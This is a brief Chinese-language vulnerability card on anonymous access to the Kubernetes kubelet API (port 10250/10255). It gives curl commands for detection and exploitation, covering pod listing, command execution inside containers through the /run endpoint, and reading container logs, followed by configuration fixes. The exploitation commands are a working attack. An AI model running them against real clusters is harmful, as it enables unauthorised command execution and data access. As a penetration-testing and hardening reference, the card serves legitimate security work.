---
title: [K8s] kubelet 10250 匿名访问
cve: -
severity: critical
cvss: 9.8
product: Kubernetes（kubelet anonymous-auth 开启时）
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
kubelet 的 10250 端口如果 `--anonymous-auth=true` 且没有 webhook 授权，任何人可直接 exec 进任意 pod。

## 检测
```bash
# 匿名访问
curl -k https://<node>:10250/pods

# 只读端口（10255，老版本）
curl http://<node>:10255/pods
```

返回 pod 列表 = 确认。

## 利用
```bash
# 列 pod
curl -k https://<node>:10250/pods | jq

# exec 进 pod
curl -k -X POST "https://<node>:10250/run/<ns>/<pod>/<container>" \
  -d "cmd=id"

# 读日志
curl -k "https://<node>:10250/containerLogs/<ns>/<pod>/<container>"
```

## 修复
```
kubelet 启动参数：--anonymous-auth=false
或 --authorization-mode=Webhook
关掉 10255 只读端口
```
